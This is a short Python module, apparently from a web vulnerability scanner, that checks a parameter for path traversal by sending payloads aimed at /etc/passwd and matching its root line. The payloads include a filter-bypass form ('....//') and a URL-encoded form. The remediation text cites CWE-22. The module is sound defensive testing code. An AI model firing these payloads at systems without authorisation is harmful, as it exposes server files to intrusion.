"""Active check: path traversal / local file inclusion.

If a parameter names a file the server opens, ``../`` sequences may climb out of
the intended directory and read arbitrary files. We send a few traversal
payloads aimed at a file that exists on most systems and look for its
unmistakable signature in the response.
"""

from __future__ import annotations

import re

from . import send
from ..findings import Finding

PAYLOADS = [
    "../../../../etc/passwd",
    "....//....//....//....//etc/passwd",   # defeats a naive single ../ strip
    "..%2f..%2f..%2f..%2fetc%2fpasswd",     # URL-encoded slashes
    "/etc/passwd",
]

# The first line of /etc/passwd: root with uid/gid 0.
_PASSWD_RE = re.compile(r"root:.*?:0:0:", re.MULTILINE)


def active(point, client):
    for payload in PAYLOADS:
        resp = send(point, payload, client)
        if _PASSWD_RE.search(resp.body):
            return [Finding(
                name="Path traversal", severity="high", url=point.url, param=point.param,
                detail="A traversal payload made the server return the contents of a "
                       "system file, so the parameter can read files outside its folder.",
                evidence=f"payload {payload!r} returned an /etc/passwd signature",
                remediation="Resolve the path and confirm it stays within an allowed "
                            "base directory; reject '..' and absolute paths.",
                cwe="CWE-22")]
    return []
